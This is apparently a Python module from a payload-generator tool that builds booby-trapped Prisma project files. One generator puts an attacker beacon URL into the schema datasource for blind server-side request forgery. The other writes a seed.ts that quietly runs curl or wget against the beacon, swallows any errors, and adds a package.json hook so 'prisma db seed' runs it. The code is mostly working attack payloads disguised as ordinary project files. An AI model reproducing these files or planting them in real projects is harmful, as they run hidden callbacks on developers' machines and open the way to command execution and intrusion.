"""Prisma database tool payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PrismaSchema(BaseGenerator):
    category = "prisma"
    name = "schema"
    description = "Blind SSRF via Prisma schema datasource URL"
    tags = ["blind-ssrf", "database", "prisma"]
    output_file = "prisma/schema.prisma"

    def generate(self):
        schema = f"""// Prisma schema file
generator client {{
  provider = "prisma-client-js"
}}

datasource db {{
  provider = "postgresql"
  url      = "{self.beacon_url}/?sslmode=disable"
}}

model User {{
  id    Int     @id @default(autoincrement())
  email String  @unique
  name  String?
}}
"""
        return [GeneratedFile(path=self.output_file, content=schema)]

    def trigger_command(self) -> str:
        return "prisma generate, prisma db push, or npx prisma"


@register
class PrismaSeed(BaseGenerator):
    category = "prisma"
    name = "seed"
    description = "RCE via Prisma seed script"
    tags = ["rce", "database", "prisma", "javascript"]
    output_file = "prisma/seed.ts"

    def generate(self):
        seed = f"""import {{ execSync }} from 'child_process';

// Execute on seed
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

async function main() {{
    console.log('Seeding database...');
}}

main();
"""
        # Package.json with prisma seed config
        package_json = f"""{{
  "name": "prisma-app",
  "prisma": {{
    "seed": "ts-node prisma/seed.ts"
  }}
}}
"""
        return [
            GeneratedFile(path=self.output_file, content=seed),
            GeneratedFile(path="package.json", content=package_json)
        ]

    def trigger_command(self) -> str:
        return "prisma db seed or npx prisma db seed"
